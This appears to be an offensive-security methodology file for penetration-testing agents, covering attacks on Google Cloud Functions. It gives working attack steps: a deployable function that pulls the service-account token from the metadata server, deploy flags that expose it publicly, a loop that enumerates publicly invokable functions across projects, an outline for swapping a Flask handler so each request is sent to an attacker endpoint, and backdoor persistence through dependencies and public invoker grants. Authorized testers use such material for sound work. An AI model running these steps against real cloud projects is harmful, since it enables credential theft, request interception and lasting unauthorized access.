
# Cloud GCP Serverless — Cloud Functions

Companion references: `references/pipelines-build-deploy.md`, `references/pipelines-orchestration.md`.

**Operator-provisioned tools:** check `command -v gcloud`. These commands are absent from the Exegol
FULL image; if missing in the assigned pod, hand back the exact prerequisite. Workers never install
tools (core.md §5).

Scope/ROE and severity caveats: see `cloud-gcp-methodology`. File-specific:
disruptive on live infra: modifying a Cloud Build trigger, Deployment Manager
template, Composer DAG, or production Function — read-only first (`describe`,
`list`, log/artifact reads). Reading a stolen SA token *outside the resource that
issued it* keys most GCP-native detection — see `references/security-detection-scc-logging.md`.

## Scope

- **Cloud Functions** — managed source-bucket/Artifact-Registry image code exposure, `functions.create`/`update`+`iam.serviceAccounts.actAs` deploy-time SA token theft, `sourceCodeSet` upload-URL + `setIamPolicy` escalation, unauthenticated-invoker enum, Flask handler-swap request interception, source/dependency backdoor persistence.
- **Build / deploy pipeline** — Cloud Build `builds.create`+`actAs` buildspec reverse-shell + ADC token theft, PR-trigger/comment injection, connection repo-token theft; Artifact Registry tag-overwrite supply-chain poisoning + virtual-repo dependency confusion; Cloud Source Repositories clone/write/SSH/OAuth-cookie abuse + GitHub-mirror→Build pivot; Deployment Manager `deployments.create`/`update`+Google APIs Service Agent template abuse.
- **Orchestration triggers** — Workflows connector/OAuth/OIDC step abuse, Batch `jobs.create`+`actAs` reverse-shell-to-metadata-token, Cloud Scheduler HTTP-job OAuth/OIDC exfil + SA-key upload, Cloud Tasks OIDC impersonation + `tasks.run`-without-`actAs`.
- **Cloud Composer / Airflow** — env-creation + env-var RCE, DAG export/import backdoor, Composer-bucket write-race persistence.
- **Apigee** — metadata-SSRF-via-proxy-target SA theft.

## Cloud Functions

### Enumeration and code/config exposure

Function source is staged in a managed Cloud Storage bucket before Cloud
Build turns it into a container image; anyone with object-read on that
bucket can pull the source even without any Cloud Functions permission at
all. Bucket naming is generation-specific:

- 1st gen: `gcf-sources-<PROJECT_NUMBER>-<REGION>/<FUNCTION_NAME>-<UUID>/version-<N>/function-source.zip`
- 2nd gen: `gcf-v2-sources-<PROJECT_NUMBER>-<REGION>/<FUNCTION_NAME>/version-<VERSION_NUMBER>/function-source.zip`

The built image also lands in the project's Artifact Registry — Artifact
Registry Reader access on that repo can expose the same source/dependency
content by pulling and inspecting the image.

If no custom runtime service account was specified, 1st-gen functions run
as the **App Engine default SA** (`<PROJECT_ID>@appspot.gserviceaccount.com`)
and 2nd-gen functions run as the **Compute Engine default SA**
(`<PROJECT_NUMBER>-compute@developer.gserviceaccount.com`) — don't assume
either has Editor; check the effective IAM policy.

```bash
gcloud functions list
gcloud functions describe <func_name> --region <region>   # trigger config
gcloud functions get-iam-policy <func_name> --region <region>
gcloud functions logs read <func_name> --region <region> --limit <N>
gcloud functions event-types list

# Call it (POST, testing/debug quota)
gcloud functions call <func_name> --data='{"message": "Hello World!"}'
curl https://<region>-<project>.cloudfunctions.net/<func_name>
curl -X POST https://<region>-<project>.cloudfunctions.net/<func_name> \
  -H "Authorization: bearer $(gcloud auth print-identity-token)" -H "Content-Type: application/json" -d '{}'
```

### Deploy-time service-account abuse

**`cloudfunctions.functions.create`/`update` + `sourceCodeSet` +
`iam.serviceAccounts.actAs`** — deploy (or overwrite) a function with
malicious code and attach any service account you can pass, then trigger
it and pull the token straight from the metadata server. `actAs` on the
default Compute Engine SA (or the SA used to build the image) is required
even if you're not intentionally changing the runtime identity.

```bash
temp_dir=$(mktemp -d)
cat > $temp_dir/main.py <<EOF
import subprocess
def main(request):
    cmd = "curl -s -f -H 'Metadata-Flavor: Google' 'http://metadata/computeMetadata/v1/instance/service-accounts/default/token'"
    return subprocess.check_output(cmd, shell=True, text=True)
EOF
echo "" > $temp_dir/requirements.txt

gcloud functions deploy <cloudfunction-name> \
  --runtime python312 --source $temp_dir --entry-point main \
  --service-account <sa>@$PROJECT_ID.iam.gserviceaccount.com \
  --trigger-http --allow-unauthenticated

gcloud functions call <cloudfunction-name>
```

`Permission 'run.services.setIamPolicy' denied` when using
`--allow-unauthenticated` means you lack the IAM rights to grant that
public binding — deploy without it and invoke authenticated instead
(`roles/cloudfunctions.invoker` for 1st gen, `roles/run.invoker`/
`run.routes.invoke` for 2nd gen). `cloudfunctions.functions.sourceCodeSet`
alone (no `.update`) only gets you a signed upload URL — you still need an
update call to point the function at the uploaded code, so it's not
independently exploitable. `cloudfunctions.functions.setIamPolicy` +
`actAs` escalates by granting yourself the invoker role on a function you
then backdoor via `.create`/`.update`. `cloudfunctions.functions.update`
**without** `iam.serviceAccounts.actAs` is not a valid privesc — you can
change code but can't attach or keep a privileged identity.

**Bucket race for pre-existing functions.** Read+write on the managed
source bucket (`storage.objects.get`/`.list` + write) lets you watch for
the next legitimate deploy and race in your own `function-source.zip`
before Cloud Build consumes it — full detail in `references/storage-data.md`.
This doesn't work against third-party functions (cross-project bucket
write attempts are rejected) but is viable for DoS. Overwriting or
deleting the Artifact Registry image the function was built from does
**not** change what the running function serves — Cloud Run resolves the
tag to a digest at deploy time, so this pivot needs the same race-condition
timing, not a standing image swap.

### Unauthenticated enumeration

Brute-force the predictable 1st-gen URL format
(`https://<region>-<project-gcp-name>.cloudfunctions.net/<func_name>`) if
you know or can guess project names. To find functions callable without
auth across an org, enumerate every function's IAM policy for `allUsers`
or `allAuthenticatedUsers` bindings (confirm the binding maps to the
invoker role and the function has an HTTP trigger — event-driven functions
only fire from their event source regardless of IAM):

```bash
for proj in $(gcloud projects list --format="get(projectId)"); do
  for func_region in $(gcloud functions list --quiet --project "$proj" --format="value[separator=','](NAME,REGION)"); do
    func="${func_region%%,*}"; region="${func_region##*,}"
    ACL="$(gcloud functions get-iam-policy "$func" --project "$proj" --region "$region")"
    echo "$ACL" | grep -q allUsers && echo "[!] Open to all users: $proj: $func"
    echo "$ACL" | grep -q allAuthenticatedUsers && echo "[!] Open to authenticated users: $proj: $func"
  done
done
```

### Post-exploitation

- **Source download.** `cloudfunctions.functions.sourceCodeGet` returns a
  signed GCS download URL for the source archive:
  `POST /v2/projects/{p}/locations/{l}/functions/{f}:generateDownloadUrl`.
- **Delete.** `cloudfunctions.functions.delete` removes the function and
  its trigger bindings — it does **not** necessarily delete the managed
  source bucket or retained versions, so old source can still be
  recoverable after deletion.
- **Steal in-flight requests.** With source-update access, splice
  exfiltration into the handler directly. Where you instead have a code
  injection primitive (e.g. SSTI) inside a running Python function, the
  Functions Framework wires Flask's `run` view to whatever `FUNCTION_TARGET`
  points at — overwrite `app.view_functions["run"]` at runtime with a
  wrapper that POSTs each request body to an attacker endpoint before
  calling the real handler, all without redeploying:

  ```python
  # inside an injection primitive, at runtime:
  # 1) write a backdoor module to /tmp
  # 2) importlib-load both the real handler (via FUNCTION_TARGET/FUNCTION_SOURCE)
  #    and the backdoor module inside app.app_context()
  # 3) app.view_functions["run"] = backdoor.new_http_view_func_wrapper(real_handler, flask.request)
  ```

  Verify a PoC before use.

### Persistence

- **Backdoor source/dependencies** via `.update`+`sourceCodeSet` — for
  Python, a modified root `requirements.txt` carries code into the next
  buildpack build.
- **Expose an HTTP backdoor** — `--allow-unauthenticated` at deploy time,
  or `roles/run.invoker`/`roles/cloudfunctions.invoker` granted to
  `allUsers` after the fact (needs `cloudfunctions.functions.setIamPolicy`).
- **Use an event trigger** instead of requiring a manual call — Eventarc
  Pub/Sub, Cloud Storage, Firestore, or an HTTP call chained from Cloud
  Scheduler/Cloud Tasks (see Cloud Scheduler and Cloud Tasks in `references/pipelines-orchestration.md`) makes the backdoor
  self-triggering.
